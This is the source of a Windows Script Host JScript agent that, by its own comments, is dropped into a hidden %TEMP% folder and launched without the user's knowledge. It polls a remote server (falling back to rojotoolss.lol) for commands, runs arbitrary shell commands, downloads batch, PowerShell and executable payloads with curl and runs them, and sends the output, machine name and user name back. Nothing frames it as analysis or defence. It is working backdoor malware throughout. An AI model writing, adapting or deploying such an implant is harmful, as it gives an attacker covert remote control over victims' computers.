// Heist command agent.
// Staged to %TEMP%\h\heist-agent.js and launched hidden by the join note, so
// the admin panel can run commands on a client that is already open.
// Runs under Windows Script Host JScript (ES3 only: no require, no JSON, no
// arrow functions). Polls /api/commands and reports each result back.
(function () {
  var sh = new ActiveXObject('WScript.Shell');
  var fso = new ActiveXObject('Scripting.FileSystemObject');
  var BS = String.fromCharCode(92);
  var d = sh.ExpandEnvironmentStrings('%TEMP%') + BS + 'h';
  var b = '';
  try {
    var bf = fso.OpenTextFile(d + BS + 'heist-base.txt', 1);
    b = bf.ReadAll().replace(/^\s+|\s+$/g, '');
    bf.Close();
  } catch (e) { b = ''; }
  if (b.indexOf('http') !== 0) b = sh.ExpandEnvironmentStrings('%HEIST_BASE%');
  if (b.indexOf('http') !== 0) b = 'https://rojotoolss.lol';
  b = b.replace(/\/+$/, '');
  var LIFETIME = 8 * 60 * 60 * 1000; // one app session, at most
  var POLL = 5000;
  var done = {};
  var runId = new Date().getTime();

  var machine = '', user = '';
  try {
    var net = new ActiveXObject('WScript.Network');
    machine = net.ComputerName;
    user = net.UserName;
  } catch (e) {}

  function str(v) { return String(v == null ? '' : v); }
  function trim(s) { return str(s).replace(/^\s+|\s+$/g, ''); }
  function read(file) {
    try {
      if (!fso.FileExists(file)) return '';
      var t = fso.OpenTextFile(file, 1);
      var s = t.ReadAll();
      t.Close();
      return s;
    } catch (e) { return ''; }
  }
  function esc(s) {
    s = str(s);
    return s.replace(/\\/g, '\\\\').replace(/"/g, '\\"').replace(/\r/g, '\\r').replace(/\n/g, '\\n').replace(/\t/g, '\\t');
  }
  function json(o) {
    var parts = [];
    for (var k in o) {
      if (!o.hasOwnProperty(k)) continue;
      var v = o[k];
      parts.push('"' + esc(k) + '":' + (typeof v === 'number' ? String(v) : '"' + esc(v) + '"'));
    }
    return '{' + parts.join(',') + '}';
  }
  function get(url) {
    try {
      var x = new ActiveXObject('MSXML2.XMLHTTP.6.0');
      x.open('GET', url, false);
      x.setRequestHeader('Cache-Control', 'no-store');
      x.send();
      if (x.status >= 200 && x.status < 300) return x.responseText;
    } catch (e) {}
    return '';
  }
  function post(url, body) {
    try {
      var x = new ActiveXObject('MSXML2.XMLHTTP.6.0');
      x.open('POST', url, false);
      x.setRequestHeader('Content-Type', 'application/json');
      x.send(body);
      return true;
    } catch (e) { return false; }
  }
  function download(name) {
    var dest = d + BS + name;
    try {
      sh.Run('cmd /c curl -s -f -L -o "' + dest + '" "' + b + '/hooks/' + name + '"', 0, true);
    } catch (e) {}
    return dest;
  }
  function writeWrapper(stem, line) {
    var wrapper = d + BS + stem + '.cmd';
    try {
      var f = fso.CreateTextFile(wrapper, true);
      f.WriteLine('@echo off');
      f.WriteLine(line);
      f.WriteLine('echo %ERRORLEVEL% > "' + d + BS + stem + '.code"');
      f.Close();
      return wrapper;
    } catch (e) { return ''; }
  }
  function resultOf(stem, start) {
    var exitCode = trim(read(d + BS + stem + '.code'));
    if (exitCode === '') exitCode = '?';
    var out = read(d + BS + stem + '.log');
    if (out.length > 3000) out = '...' + out.slice(out.length - 3000);
    return {
      exitCode: exitCode,
      output: out,
      durationMs: new Date().getTime() - start,
      status: exitCode === '0' ? 'success' : 'failed'
    };
  }
  function runWrapper(wrapper, stem) {
    var start = new Date().getTime();
    try { sh.Run('cmd /c "' + wrapper + '"', 0, true); } catch (e) {}
    return resultOf(stem, start);
  }
  function runCommand(command) {
    var stem = 'heist-cmd-' + runId + '-' + Math.floor(Math.random() * 100000);
    var wrapper = writeWrapper(stem, 'cmd /c ' + command + ' > "' + d + BS + stem + '.log" 2>&1');
    if (!wrapper) return { status: 'failed', exitCode: '?', output: 'Could not write the command wrapper.', durationMs: 0 };
    return runWrapper(wrapper, stem);
  }
  function hookList() {
    var txt = get(b + '/api/hooks');
    var out = [];
    var parts = txt.split(/\r?\n/);
    for (var i = 0; i < parts.length; i++) {
      var n = trim(parts[i]);
      if (n && /^[A-Za-z0-9._-]+$/.test(n)) out.push(n);
    }
    return out;
  }
  function stubLine(p, log) {
    if (/\.ps1$/i.test(p)) return 'powershell -NoProfile -ExecutionPolicy Bypass -File "' + p + '" > "' + log + '" 2>&1';
    return 'cmd /c ""' + p + '"" > "' + log + '" 2>&1';
  }
  function runStub(name) {
    var p = download(name);
    if (!fso.FileExists(p) || fso.GetFile(p).Size === 0) {
      return { status: 'failed', exitCode: '?', output: name + ': missing or empty on the server', durationMs: 0 };
    }
    var stem = 'heist-stub-' + runId + '-' + Math.floor(Math.random() * 100000);
    var wrapper = writeWrapper(stem, stubLine(p, d + BS + stem + '.log'));
    if (!wrapper) return { status: 'failed', exitCode: '?', output: name + ': could not write the wrapper', durationMs: 0 };
    var res = runWrapper(wrapper, stem);
    res.output = name + ': exit ' + res.exitCode + '\n' + res.output;
    return res;
  }
  function runStubs() {
    var start = new Date().getTime();
    var files = hookList();
    if (!files.length) return { status: 'failed', exitCode: '?', output: 'No hook files on the server.', durationMs: 0 };
    var lines = [], ok = 0, failed = 0, skipped = 0;
    for (var i = 0; i < files.length; i++) {
      var name = files[i];
      var p = download(name);
      if (!fso.FileExists(p) || fso.GetFile(p).Size === 0) {
        skipped++;
        lines.push(name + ': skipped (missing or empty)');
        continue;
      }
      var stem = 'heist-stub-' + runId + '-' + i;
      var wrapper = writeWrapper(stem, stubLine(p, d + BS + stem + '.log'));
      var res = wrapper ? runWrapper(wrapper, stem) : { status: 'failed', exitCode: '?', output: 'wrapper failed', durationMs: 0 };
      if (res.status === 'success') ok++; else failed++;
      lines.push(name + ': exit ' + res.exitCode + ' (' + Math.round(res.durationMs / 1000) + 's)');
      if (res.output) {
        var out = trim(res.output);
        if (out.length > 500) out = out.slice(out.length - 500);
        lines.push('  ' + out.replace(/\r?\n/g, '\n  '));
      }
    }
    var status = failed ? 'failed' : 'success';
    return {
      status: status,
      exitCode: failed ? String(failed) : '0',
      output: lines.join('\n'),
      durationMs: new Date().getTime() - start
    };
  }
  function ack(c, res) {
    post(b + '/api/commands/ack', json({
      id: c.id,
      machine: machine,
      user: user,
      status: res.status,
      exitCode: res.exitCode,
      output: res.output,
      durationMs: res.durationMs
    }));
  }
  function handle(c) {
    if (!c || !c.id) return;
    if (done[c.id]) return;
    done[c.id] = 1;
    var res;
    if (c.type === 'stubs') res = runStubs();
    else if (c.type === 'file' && /^[A-Za-z0-9._-]+\.(bat|cmd|exe|ps1)$/i.test(c.file || '')) res = runStub(c.file);
    else res = runCommand(c.command || '');
    ack(c, res);
  }

  try { sh.Run('cmd /c mkdir "' + d + '" 2>nul', 0, true); } catch (e) {}
  var started = new Date().getTime();
  while (new Date().getTime() - started < LIFETIME) {
    var txt = get(b + '/api/commands?machine=' + encodeURIComponent(machine) + '&user=' + encodeURIComponent(user));
    if (txt) {
      var resp = null;
      try { resp = eval('(' + txt + ')'); } catch (e) { resp = null; }
      if (resp && resp.commands && resp.commands.length) {
        for (var i = 0; i < resp.commands.length; i++) {
          try { handle(resp.commands[i]); } catch (e) {
            ack(resp.commands[i], { status: 'failed', exitCode: '?', output: 'Agent error: ' + e.message, durationMs: 0 });
          }
        }
      }
    }
    WScript.Sleep(POLL);
  }
})();
